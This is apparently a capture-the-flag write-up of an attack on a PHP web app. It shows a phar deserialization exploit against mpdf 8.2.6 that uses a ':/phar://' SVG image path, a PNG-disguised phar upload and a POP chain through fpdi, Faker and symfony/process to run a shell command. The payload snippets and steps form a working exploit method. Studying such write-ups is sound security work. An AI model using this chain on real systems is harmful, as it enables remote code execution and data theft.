Navigating to the website redirects us to `/login.php` with a generic login screen.

![PHP web app login screen](./images/login-screen-php.png)

Trying typical credentials like `admin:admin` do not work. Clicking "Sign up" redirects to `/register.php`.

![PHP create account screen](./images/register-php.png)

We can register a new account with any credentials, here `test:test` was used.

After loggin in we the new credentials we get redirected to `/index.php`.

![PHP dashboard](./images/dashboard-php.png)

![PHP Client view](./images/client-view-php.png)

We are able to view, create, edit and delete clients and archives for each client. There is also a "Settings" page.

![PHP settings screen](./images/settings-php.png)

Here we can select and update the profile picture. Selecting some random file tells us what conditions have to be met.

![PHP image error](./images/invalid-file.png)

Successfully updating the avatar changes the displayed image, and we know its URL:

![PHP avatar updated](./images/updated-av.png)

![PHP image location](./images/path-to-file.png)

The last feature is generatic a PDF report by clicking the "Generate Report" button on the dashboard.

![Generated report](./images/revenue-report.png)

The clients data, and the user's username and avatar are included in the generated PDF.

### Enumerating versions and source code

The app's source code and Dockerfile are readable. There are dependencies installed with composer.

```Dockerfile
RUN composer require mpdf/mpdf:8.2.6 \
    fakerphp/faker:1.12.0 \
    symfony/process:4.1
```

`mpdf` is a library used to generate PDFs from HTML.

```php
// Generate PDF
$mpdf = new \Mpdf\Mpdf(['tempDir' => __DIR__ . '/../tmp', 'debug' => true]);
$mpdf->WriteHTML($html);
$mpdf->Output('revenue_report_' . date('Y-m-d') . '.pdf', 'I');
```

Searching reveals [CVE-2019-1000005](https://nvd.nist.gov/vuln/detail/CVE-2019-1000005) affecting much older versions of mpdf (<= 7.1.7) - a phar deserialization vulnerability which can lead to RCE.

More searching can bring up these resources:
- https://medium.com/@brun0ne/rce-via-a-malicious-svg-in-mpdf-216e613b250b (my article disclosing the behavior)
- https://hackaday.com/2025/11/21/this-week-in-security-cloudflare-wasnt-dns-badaudio-and-not-a-vuln/

...which claim that it's possible to bypass the fix to that CVE and trigger phar deserialization in mpdf 8.2.6.

For the attack to work we need:
- PHP < 8.0 (confirmed by HTTP headers)
- A PHP app which uses mpdf to generate a PDF including a user-controlled SVG image
- A way to upload a malicious PHAR archive to the target
- A POP (property oriented programming) chain which will execute the payload - gadgets found in the app's code or dependencies

Phar archives can have any arbitrary bytes at the beginning, including PNG magic bytes, so we can upload a phar archive as a profile picture. Then, we can upload a malicious SVG referencing the uploaded archive, which will trigger the deserialization and the payload.

So, the last missing piece of the puzzle is the POP chain.

## Preparation

A POP chain can be built with the following elements:
1. A trigger: a class with either a `__wakeup()` or a `__destruct()` method which calls another method on one of the object's properties.
2. A pivot: a class with a `__call()` catch-all method, which we can use to redirect the control flow to any other function.
3. A sink: a class with a potentially dangerous method (for example, executing shell commands) which acts based on the object's properties (not arguments).

### The trigger

Let's first look for a trigger. We can check mpdf's dependencies on [the packagist website](https://packagist.org/packages/mpdf/mpdf#v8.2.6).

![mpdf dependencies](./images/mpdf-deps.png)

One of the dependencies is [setasign/fpdi](https://github.com/Setasign/FPDI). This library has a `PdfReader` class with this method:

```php
public function __destruct()
{
    if ($this->parser !== null) {
        /** @noinspection PhpInternalEntityUsedInspection */
        $this->parser->cleanUp();
    }
}
```

We can set the `$this->parser` property to any object we want, which will cause PHP to try executing `cleanUp()` on it.

This gadget can also be found by building the Dockerfile locally, executing bash in the container, and grepping for `__destruct` and `__wakeup` in the `vendor` directory.

### The pivot

Finding a class with a potentially useful/dangerous `cleanUp` method is very unlikely. If instead we find a class with a suitable `__call` method, we can use it to pivot.

One of the dependencies, Faker, is set to an old version - 1.12.0. The changelog says this about the next patch:

![Faker v1.12.1 changelog](./images/faker-1.png)

Git diff of v1.12.1:

![Faker v1.12.1 git diff](./images/faker-2.png)

This looks like a patch preventing deserialization attacks which use the `Generator` class as a gadget.

The `Generator` class has these methods:

```php
public function __call($method, $attributes)
{
    return $this->format($method, $attributes);
}

// ...

public function format($formatter, $arguments = [])
{
    return call_user_func_array($this->getFormatter($formatter), $arguments);
}

// ...

public function getFormatter($formatter)
{
    if (isset($this->formatters[$formatter])) {
        return $this->formatters[$formatter];
    }

    // ...
}
```

This is a perfect pivot gadget which will allow us to redirect the flow to another function by setting the `$this->formatters` property.

This gadget can also be found by building the Dockerfile locally, executing bash in the container, and grepping for `__call` in the `vendor` directory.

### The sink

There is another library installed with an old version - `symfony/process:4.1`.

It contains a `Process` class with has a `start` method, which executes the `$commandline` property in a shell.

```php
public function start(callable $callback = null, array $env = [])
{
    // ...
    $this->process = proc_open($commandline, $descriptors, $this->processPipes->pipes, $this->cwd, $envPairs, $options);
    // ...
}
```

### Building the PHAR archive

We can write a [PHP script](./files/generate-phar.php) which generates the malicious PHAR archive with the above gadgets.

The script prepends PNG magic bytes to the stub, which makes the resulting file pass MIME type checks.

```sh
$PNG_SIGNATURE = "\x89PNG\r\n\x1a\n";
$phar->setStub($PNG_SIGNATURE . '<?php __HALT_COMPILER(); ?>');
```

### Malicious SVG

The deserialization will be triggered by a malicious SVG uploaded as a profile picture during the PDF generation.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg width="100" height="100">
    <circle cx="50" cy="50" r="40" stroke="green" stroke-width="4" fill="yellow" />
    <image xlink:href=":/phar:///var/www/html/uploads/PHAR.png" x="0" y="0" height="50px" width="50px" />
</svg>
```

Where `PHAR.png` will be replaced with the name of the phar archive uploaded earlier.

`mpdf` first checks for the path starting with blacklisted stream wrappers, including `phar://`, and **then** performs additional operations on the path, which get rid of the `:/` at the beginning. This tricks the library into deserializing the phar, executing the payload.

## Executing the attack

### Generating the malicious PHAR

The payload is set to a copy the flag into an accessible location.

```php
// 1. Sink
$cmd = "cp /flag.txt /var/www/html/uploads/";
$process = new \Symfony\Component\Process\Process($cmd);
```

Generating and renaming the file:

```php
$ php --define phar.readonly=0 generate-phar.php
[-] Generating Payload...
[+] Phar created: poc.phar
[+] Chain: PdfReader -> Faker -> Symfony\Process::run()
$ mv poc.phar poc.png
```

### Uploading the malicious PHAR

![PHAR as the profile picture](./images/av-phar.png)

In the page source we can see the uploaded image located in `/uploads/user_2_1768437548.png`.

### Uploading the malicious SVG

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg width="100" height="100">
    <circle cx="50" cy="50" r="40" stroke="green" stroke-width="4" fill="yellow" />
    <image xlink:href=":/phar:///var/www/html/uploads/user_2_1768437548.png" x="0" y="0" height="50px" width="50px" />
</svg>
```

![Malicious SVG as the profile picture](./images/svg-pfp.png)

### Trigger (generating a report)

The report generation is expected to error (the payload was executed anyway).

![Generation process hangs](./images/report_error.png)

### Grabbing the flag

The flag can now be read by hitting `/uploads/flag.txt`.
